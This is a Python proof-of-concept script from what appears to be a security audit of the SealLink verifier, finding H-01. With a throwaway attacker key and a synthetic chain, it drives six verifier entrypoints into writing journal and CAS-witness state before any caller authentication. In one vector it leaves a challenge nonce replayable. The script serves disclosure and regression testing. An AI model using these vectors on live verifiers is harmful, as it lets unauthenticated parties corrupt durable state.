#!/usr/bin/env python3
"""PoC H-01 [HIGH]: D21-FIX-24 (R20-6 H-01) Incomplete — Residual Unauthenticated Pre-Auth
FencedJournal & External CAS Witness Mutation Across 5+ Verifier Entrypoints.

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  D21-FIX-24 closed pre-auth journal mutation in verify_federation_disclosure, verify_migration,
  verify_statement, verify_owner_command, and _verify_backing_grant_chain (issuer branch),
  but missed FIVE+ additional public verification entrypoints that still invoke
  `_verify_rebound_pin(..., journal=journal)` or `verify_origin_and_status(..., journal=journal)`
  strictly BEFORE authenticating the caller:
    1. admit_and_reserve -> _verify_named_recipient_auth (tools/seallink_verifier.py:14461 via :14682)
    2. verify_session_open -> _verify_named_recipient_auth (tools/seallink_verifier.py:14461 via :16466)
    3. verify_auth_challenge (tools/seallink_verifier.py:4522 — before sets.auth membership check at :4539,
       leaving auth_nonces[nonce]["used"] == False so the same challenge nonce can be replayed!)
    4. verify_assent / verify_contract_assents (tools/seallink_verifier.py:8528 & :8591 — before
       verify_ward_approvals at :8560 / verify_signature_set(expected_policy=party["signing_policy"]) at :8627)
    5. verify_termination ward branch (tools/seallink_verifier.py:13587 — before verify_ward_approvals at :13597)
    6. verify_set_entry (tools/seallink_verifier.py:4101 — mutates journal + CAS even with entry_proof=None!)

Attacker Model:
  Unauthenticated caller holding ZERO victim, issuer, guardian, or executor keys. Using only
  their own throwaway keypair (`k_atk`) + ANY public ended origin bundle (`SUBJECT_ENDED`), the
  attacker forces durable closure appends AND advances external CAS witness `pos` + `commitment`
  on every refused unauthenticated request.

Runs with strict Draft 2020-12 JSON Schema validation (`enforce_schemas=True, require_jsonschema=True`).
Includes explicit POSITIVE EXPLOIT ASSERTIONS across all 6 vectors and NEGATIVE CONTROL on the
already-fixed `verify_federation_disclosure` entrypoint (0 writes / 0 CAS advances).
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def fresh_journal(label: str) -> tuple[FencedJournal, dict[str, Any]]:
    jid = h32(label)
    j = FencedJournal(jid, write_token=1, chain_scope=CHAIN_SCOPE)
    ew = {
        "journal_id": jid,
        "pos": j.pos,
        "commitment": j.commitment,
        "active_write_token": 1,
        "network": "main",
        "genesis": GENESIS,
    }
    j.external_witness = ew
    return j, ew


def build_world() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    tip_hash = bh(tip_h)

    k_fund = kp("fund")
    fund_txid = h32("fund")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        return {
            "txid": txid,
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "confirmations": tip_h - h + 1,
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": {str(o["vout"]): o for o in outs},
        }

    txs: dict[str, Any] = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1000000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
    }
    names: dict[str, Any] = {}

    def add_name(name: str, reg_txid: str, owner_k: dict[str, Any], val: dict[str, Any], h_reg: int) -> dict[str, Any]:
        vb = json.dumps(val, separators=(",", ":"), sort_keys=True).encode()
        out_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(owner_k["spk"]), name=name.encode(), rand=h32(name).encode()[:20], value=vb).hex()
        txs[reg_txid] = mk_tx(reg_txid, h_reg, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_spk}], version=0x7100)
        reg_op = {"txid": reg_txid, "vout": 0}
        names[name] = {
            "name": name,
            "registration": reg_op,
            "owner_policy": owner_k["owner_pol"],
            "expires_in": 35000,
            "history_truncated": False,
            "updates": [
                {
                    "op": "NAME_FIRSTUPDATE",
                    "txid": reg_txid,
                    "vout": 0,
                    "confirmed_height": h_reg,
                    "block_hash": bh(h_reg),
                    "output_script_hex": out_spk,
                    "owner_policy": owner_k["owner_pol"],
                    "firstupdate_self_funded": True,
                }
            ],
        }
        return reg_op

    # 1. Origin certifier id/gov
    k_gov_o, k_gov_c = kp("gov-o"), kp("gov-c")
    gov_reg = add_name("id/gov", h32("gov-reg"), k_gov_o, {"link": {"cred": k_gov_c["xonly"]}}, 748100)

    # 2. Honest grant issuer id/alice (non-origin autonomous actor) + executor id/host-a
    k_alice_o, k_alice_g = kp("alice-o"), kp("alice-g")
    alice_reg = add_name("id/alice", h32("alice-reg"), k_alice_o, {"link": {"grant": k_alice_g["xonly"]}}, 748110)
    k_exec = kp("host-a-exec")

    # 3. Public ended autonomous origin id/dead-org (attacker has ZERO keys!)
    k_dead_o, k_dead_g, k_dead_init = kp("dead-o"), kp("dead-g"), kp("dead-init")
    k_dead_bind, k_dead_stat = kp("dead-bind"), kp("dead-stat")
    seals_tx = h32("dead-seals")
    txs[seals_tx] = mk_tx(
        seals_tx,
        748120,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_dead_bind["spk"]},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_dead_stat["spk"]},
        ],
    )
    dead_orig_p = {
        "type": "seallink-origin/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_class": "organization",
        "issuer": {"name": "id/gov", "registration": gov_reg, "owner_policy": k_gov_o["owner_pol"], "role_policy": k_gov_c["role_pol"]},
        "request_sha256": h32("dead-req"),
        "subject_initial_key": k_dead_init["xonly"],
        "binding_seal": {"txid": seals_tx, "vout": 0, "script_policy": k_dead_bind["owner_pol"]},
        "status_seal": {"txid": seals_tx, "vout": 1, "script_policy": k_dead_stat["owner_pol"]},
        "claims": {"intended_name": "id/dead-org", "intended_owner_policy": k_dead_o["owner_pol"]},
        "name_recovery": {"mode": "none"},
    }
    dead_orig_env = sign_env(dead_orig_p, k_gov_c)
    dead_oid = sl.object_id(dead_orig_p)
    orig_anc_tx = h32("dead-orig-0x09")
    txs[orig_anc_tx] = mk_tx(orig_anc_tx, 748130, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(dead_orig_env)).hex()}])

    dead_reg = add_name("id/dead-org", h32("dead-reg"), k_dead_o, {"link": {"origin": dead_oid, "grant": k_dead_g["xonly"]}}, 748150)
    b1_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": dead_oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/dead-org",
        "registration": dead_reg,
        "owner_policy": k_dead_o["owner_pol"],
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("dead-bind-0x0c")
    txs[bind_tx] = mk_tx(
        bind_tx,
        748160,
        [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=dead_reg["txid"], reg_vout=0).hex()}],
        inputs=[{"prev_txid": seals_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_dead_bind["cpk"]]}],
    )
    txs[seals_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx

    # End id/dead-org via seallink-end/1 + 0x0d spending status_seal
    end_p = {
        "type": "seallink-end/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": dead_oid,
        "issuer": {"name": "id/gov", "registration": gov_reg, "owner_policy": k_gov_o["owner_pol"], "role_policy": k_gov_c["role_pol"]},
        "status_prev_outpoint": {"txid": seals_tx, "vout": 1},
        "reason": "dissolution",
        "basis_sha256": h32("dead-basis"),
        "issued_at": block_times["748200"],
    }
    end_env = sign_env(end_p, k_gov_c)
    end_tx = h32("dead-end-0x0d")
    txs[end_tx] = mk_tx(
        end_tx,
        748200,
        [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex()}],
        inputs=[{"prev_txid": seals_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_dead_stat["cpk"]]}],
    )
    txs[seals_tx]["outputs"]["1"]["spent_by_txid"] = end_tx

    dead_ob = {
        "origin": dead_orig_env,
        "origin_anchor_txid": orig_anc_tx,
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "end_record": end_env,
        "end_txid": end_tx,
    }

    # 4. Honest root grant issued by id/alice naming id/dead-org as recipient.mode == "name"
    #    (publicly observable grant; attacker does NOT hold id/dead-org's keys OR id/alice's keys!)
    k_gseal = kp("grant-seal")
    gseal_tx = h32("grant-seal-tx")
    txs[gseal_tx] = mk_tx(gseal_tx, 748500, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_gseal["spk"]}])
    gseal = {"txid": gseal_tx, "vout": 0, "script_policy": k_gseal["owner_pol"]}
    dead_pin = {"name": "id/dead-org", "registration": dead_reg, "owner_policy": k_dead_o["owner_pol"]}
    root_gp = {
        "type": "seallink-grant/1",
        "network": "main",
        "genesis": GENESIS,
        "issuer": {"name": "id/alice", "registration": alice_reg, "owner_policy": k_alice_o["owner_pol"], "role_policy": k_alice_g["role_pol"]},
        "recipient": {"mode": "name", **dead_pin},
        "executor": {"name": "id/host-a", "key": k_exec["xonly"]},
        "capabilities": [{"action": "mail/read", "target": "mailbox:id/alice:inbox"}],
        "not_before_height": 749000,
        "not_after_height": 760000,
        "recent_block": bh(749000),
        "revocation": {"mode": "seal", "construction": "W", "kind": "revocable", "seal": gseal},
    }
    root_grant = sign_env(root_gp, k_alice_g)
    root_gid = sl.object_id(root_gp)
    iss_prep = {"type": "seallink-issuance/1", "genesis": GENESIS, "grant_id": root_gid, "grant_content_addr": sl.content_addr(root_grant)}
    iss_tx = h32("grant-iss-0x01")
    txs[iss_tx] = mk_tx(iss_tx, 749005, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x01, sl.signing_digest(iss_prep).hex()).hex()}])

    cv = ChainView(
        {
            "network": "main",
            "genesis": GENESIS,
            "tip_height": tip_h,
            "tip_hash": tip_hash,
            "tip_header_time": now,
            "tip_first_sight": now,
            "clock_watermark": now - 600,
            "best_header_height": tip_h,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "now": now,
            "observed_at": now,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": tip_h, "hash": tip_hash},
                "end": {"height": tip_h, "hash": tip_hash},
            },
            "comparison_peers": [{"peer": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
            "blocks": blocks,
            "block_times": block_times,
            "txs": txs,
            "names": names,
        }
    )

    return {
        "chain": cv,
        "now": now,
        "gov_reg": gov_reg,
        "alice_reg": alice_reg,
        "alice_pin": {"name": "id/alice", "registration": alice_reg, "owner_policy": k_alice_o["owner_pol"]},
        "k_exec": k_exec,
        "dead_oid": dead_oid,
        "dead_ob": dead_ob,
        "dead_pin": dead_pin,
        "k_dead_g": k_dead_g,
        "root_grant": root_grant,
        "root_gid": root_gid,
        "iss_tx": iss_tx,
    }


def main() -> None:
    fx = build_world()
    chain = fx["chain"]
    v = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "federated-screening", "bearer-sessions"},
        trusted_origin_issuer_pins=[{"name": "id/gov", "registration": fx["gov_reg"]}],
    )
    # Unauthenticated attacker's throwaway keypair (ZERO victim/issuer/executor keys!)
    k_atk = kp("unauthenticated-attacker")
    exec_cfg = {"name": "id/host-a", "key": fx["k_exec"]["xonly"]}
    proof_path = [{"grant_id": fx["root_gid"], "issuance_txid": fx["iss_tx"]}]
    grant_bundle = {
        "grants": [fx["root_grant"]],
        "recipient_origin_bundle": fx["dead_ob"],
    }

    # -------------------------------------------------------------------------
    # NEGATIVE CONTROL: Already-fixed verify_federation_disclosure (D21-FIX-24:18166)
    #                   MUST NOT mutate FencedJournal or external CAS witness!
    # -------------------------------------------------------------------------
    j_neg, ew_neg = fresh_journal("j-neg-fed")
    forged_fed_gp = {
        "type": "seallink-grant/1",
        "network": "main",
        "genesis": GENESIS,
        "issuer": {**fx["alice_pin"], "role_policy": k_atk["role_pol"]},
        "recipient": {"mode": "key", "key": k_atk["xonly"]},
        "executor": exec_cfg,
        "capabilities": [{"action": "mail/read", "target": "mailbox:id/alice:inbox"}],
        "not_before_height": 749000,
        "not_after_height": 760000,
        "recent_block": bh(749000),
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": h32("dummy-seal-fed"), "vout": 0, "script_policy": k_atk["owner_pol"]},
        },
    }
    forged_fed_grant = sign_env(forged_fed_gp, k_atk)
    fed_policy = {
        "trust_root_pin": fx["alice_pin"],
        "local_executor_name": "id/host-a",
        "allowed_actions": ["mail/read"],
    }
    res_neg = v.verify_federation_disclosure(
        fed_policy,
        {"phase": "screening", "issuer_origin_bundle": fx["dead_ob"]},
        forged_fed_grant,
        chain,
        journal=j_neg,
    )
    print(f"[NEGATIVE CONTROL] verify_federation_disclosure (D21-FIX-24): {res_neg.verdict} {res_neg.refusal_code} | j.pos={j_neg.pos} ew.pos={ew_neg['pos']} closures={len(j_neg.closures)}")
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "WIRE_SIGNATURE"
    assert j_neg.pos == 0 and ew_neg["pos"] == 0 and len(j_neg.closures) == 0

    # -------------------------------------------------------------------------
    # VECTOR 1: admit_and_reserve -> _verify_named_recipient_auth (:14461)
    # -------------------------------------------------------------------------
    j1, ew1 = fresh_journal("j-vec1-admit")
    inv_p = {
        "type": "seallink-invocation/1",
        "network": "main",
        "genesis": GENESIS,
        "executor": exec_cfg,
        "action": "mail/read",
        "target": "mailbox:id/alice:inbox",
        "arguments": {"folder": "INBOX", "message_id": "msg-001"},
        "proof_path": proof_path,
        "nonce": h32("inv-nonce-1"),
        "iat": fx["now"] - 10,
        "exp": fx["now"] + 300,
    }
    inv_env = sign_env(inv_p, k_atk)  # Self-signed by attacker (NOT enrolled in id/dead-org!)
    r1 = v.admit_and_reserve(inv_env, grant_bundle, chain, j1, exec_cfg)
    print(f"[EXPLOIT 1] admit_and_reserve:      {r1.verdict} {r1.refusal_code:16s} | j.pos={j1.pos} ew.pos={ew1['pos']} closures={len(j1.closures)}")
    assert r1.verdict == "REFUSE" and r1.refusal_code == "SUBJECT_ENDED"
    assert j1.pos == 1 and ew1["pos"] == 1 and len(j1.closures) == 1

    # -------------------------------------------------------------------------
    # VECTOR 2: verify_session_open -> _verify_named_recipient_auth (:14461)
    # -------------------------------------------------------------------------
    j2, ew2 = fresh_journal("j-vec2-sess")
    sopen_p = {
        "type": "seallink-session-open/1",
        "network": "main",
        "genesis": GENESIS,
        "executor": exec_cfg,
        "proof_path": proof_path,
        "op": "open",
        "slot_binding": "slot:mail:1",
        "quotas": [],
        "nonce": h32("sess-nonce-1"),
        "iat": fx["now"] - 10,
        "exp": fx["now"] + 600,
    }
    sopen_env = sign_env(sopen_p, k_atk)  # Self-signed by attacker!
    r2 = v.verify_session_open(sopen_env, grant_bundle, chain, j2, exec_cfg)
    print(f"[EXPLOIT 2] verify_session_open:    {r2.verdict} {r2.refusal_code:16s} | j.pos={j2.pos} ew.pos={ew2['pos']} closures={len(j2.closures)}")
    assert r2.verdict == "REFUSE" and r2.refusal_code == "SUBJECT_ENDED"
    assert j2.pos == 1 and ew2["pos"] == 1 and len(j2.closures) == 1

    # -------------------------------------------------------------------------
    # VECTOR 3: verify_auth_challenge (:4522 — before sets.auth check at :4539!)
    # -------------------------------------------------------------------------
    j3, ew3 = fresh_journal("j-vec3-auth")
    nonce_ch = h32("auth-chal-nonce")
    j3.auth_nonces[nonce_ch] = {
        "purpose": "auth-challenge",
        "service_id": "https://login.example",
        "audience": "https://login.example",
        "issued_at": fx["now"] - 5,
        "expires_at": fx["now"] + 115,
        "used": False,
    }
    chal_p = {
        "type": "seallink-auth-challenge/1",
        "network": "main",
        "genesis": GENESIS,
        "service_id": "https://login.example",
        "audience": "https://login.example",
        "nonce": nonce_ch,
        "issued_at": fx["now"] - 5,
        "expires_at": fx["now"] + 115,
        "name": "id/dead-org",
        "auth_alg": "bip340",
        "auth_pubkey": k_atk["xonly"],  # Attacker's own unenrolled pubkey!
    }
    chal_env = sign_env(chal_p, k_atk)
    r3 = v.verify_auth_challenge(chal_env, chain, j3, "https://login.example", origin_bundle=fx["dead_ob"])
    print(f"[EXPLOIT 3] verify_auth_challenge:  {r3.verdict} {r3.refusal_code:16s} | j.pos={j3.pos} ew.pos={ew3['pos']} closures={len(j3.closures)} | nonce_used={j3.auth_nonces[nonce_ch]['used']}")
    assert r3.verdict == "REFUSE" and r3.refusal_code == "SUBJECT_ENDED"
    assert j3.pos == 1 and ew3["pos"] == 1 and len(j3.closures) == 1
    assert j3.auth_nonces[nonce_ch]["used"] is False

    # -------------------------------------------------------------------------
    # VECTOR 4: verify_assent (:8591 — before verify_signature_set at :8627!)
    # -------------------------------------------------------------------------
    j4, ew4 = fresh_journal("j-vec4-assent")
    contract = {
        "type": "seallink-contract/1",
        "network": "main",
        "genesis": GENESIS,
        "profile": "test/v1",
        "contract_salt": h32("csalt"),
        "parties": [
            {"party_id": "p1", "role": "buyer", "name_pin": fx["dead_pin"], "signing_policy": fx["k_dead_g"]["role_pol"]},
            {"party_id": "p2", "role": "seller", "signing_policy": k_atk["role_pol"]},
        ],
        "window": {"not_before_height": 749000, "not_after_height": 760000},
        "clause_commitments": [h32("c0")],
    }
    cid = sl.object_id(contract)
    assent_p = {
        "type": "seallink-assent/1",
        "network": "main",
        "genesis": GENESIS,
        "target_type": "seallink-contract/1",
        "target_id": cid,
        "party_id": "p1",
        "party_role": "buyer",
        "party_name": "id/dead-org",
        "issued_at": fx["now"] - 10,
        "expires_at": fx["now"] + 3600,
        "nonce": h32("anonce"),
    }
    assent_env = sign_env(assent_p, k_atk)  # Signed by k_atk, NOT party p1's signing_policy!
    r4 = v.verify_assent(assent_env, contract, fx["dead_ob"], chain, journal=j4)
    print(f"[EXPLOIT 4] verify_assent:          {r4.verdict} {r4.refusal_code:16s} | j.pos={j4.pos} ew.pos={ew4['pos']} closures={len(j4.closures)}")
    assert r4.verdict == "REFUSE" and r4.refusal_code == "SUBJECT_ENDED"
    assert j4.pos == 1 and ew4["pos"] == 1 and len(j4.closures) == 1

    # -------------------------------------------------------------------------
    # VECTOR 5: verify_termination ward branch (:13587 — before verify_ward_approvals :13597!)
    # -------------------------------------------------------------------------
    j5, ew5 = fresh_journal("j-vec5-term")
    ward_contract = {
        "type": "seallink-contract/1",
        "network": "main",
        "genesis": GENESIS,
        "profile": "test/v1",
        "contract_salt": h32("wsalt"),
        "parties": [
            {"party_id": "p1", "role": "ward", "ward_origin_id": fx["dead_oid"], "name_pin": fx["dead_pin"]},
            {"party_id": "p2", "role": "seller", "signing_policy": k_atk["role_pol"]},
        ],
        "window": {"not_before_height": 749000, "not_after_height": 760000},
        "clause_commitments": [h32("wc0")],
    }
    wcid = sl.object_id(ward_contract)
    term_p = {
        "type": "seallink-termination/1",
        "network": "main",
        "genesis": GENESIS,
        "contract_id": wcid,
        "termination_branch": "either_party",
        "reason": "unauthenticated-probe",
        "guardian_context": {"origin_id": fx["dead_oid"], "ward_name": "id/dead-org", "revision": 1, "event_class": "contract_assent"},
        "issued_at": fx["now"] - 10,
    }
    ga_dig = sl.tagged_hash("seallink-guardian-approval/1", sl.signing_digest(term_p) + (1).to_bytes(4, "big") + b"id/alice")
    term_env = {
        "payload": term_p,
        "guardian_approvals": [
            {
                "slot": 1,
                "revision": 1,
                "guardian_name": "id/alice",
                "signatures": {"policy": k_atk["role_pol"], "sigs": [{"pk": k_atk["xonly"], "sig": sl.schnorr_sign(ga_dig, k_atk["sk"])}]},
            }
        ],
    }
    r5 = v.verify_termination(term_env, ward_contract, chain, origin_bundle=fx["dead_ob"], journal=j5)
    print(f"[EXPLOIT 5] verify_termination:     {r5.verdict} {r5.refusal_code:16s} | j.pos={j5.pos} ew.pos={ew5['pos']} closures={len(j5.closures)}")
    assert r5.verdict == "REFUSE" and r5.refusal_code == "SUBJECT_ENDED"
    assert j5.pos == 1 and ew5["pos"] == 1 and len(j5.closures) == 1

    # -------------------------------------------------------------------------
    # VECTOR 6: verify_set_entry (:4101 — mutates journal + CAS even with entry_proof=None!)
    # -------------------------------------------------------------------------
    j6, ew6 = fresh_journal("j-vec6-set")
    r6 = v.verify_set_entry(None, "auth", "id/dead-org", chain, origin_bundle=fx["dead_ob"], journal=j6)
    print(f"[EXPLOIT 6] verify_set_entry:       {r6.verdict} {r6.refusal_code:16s} | j.pos={j6.pos} ew.pos={ew6['pos']} closures={len(j6.closures)}")
    assert r6.verdict == "REFUSE" and r6.refusal_code == "SUBJECT_ENDED"
    assert j6.pos == 1 and ew6["pos"] == 1 and len(j6.closures) == 1

    print("H-01 REPRODUCED SUCCESSFULLY (6/6 unauthenticated pre-auth CAS mutations confirmed).")


if __name__ == "__main__":
    main()
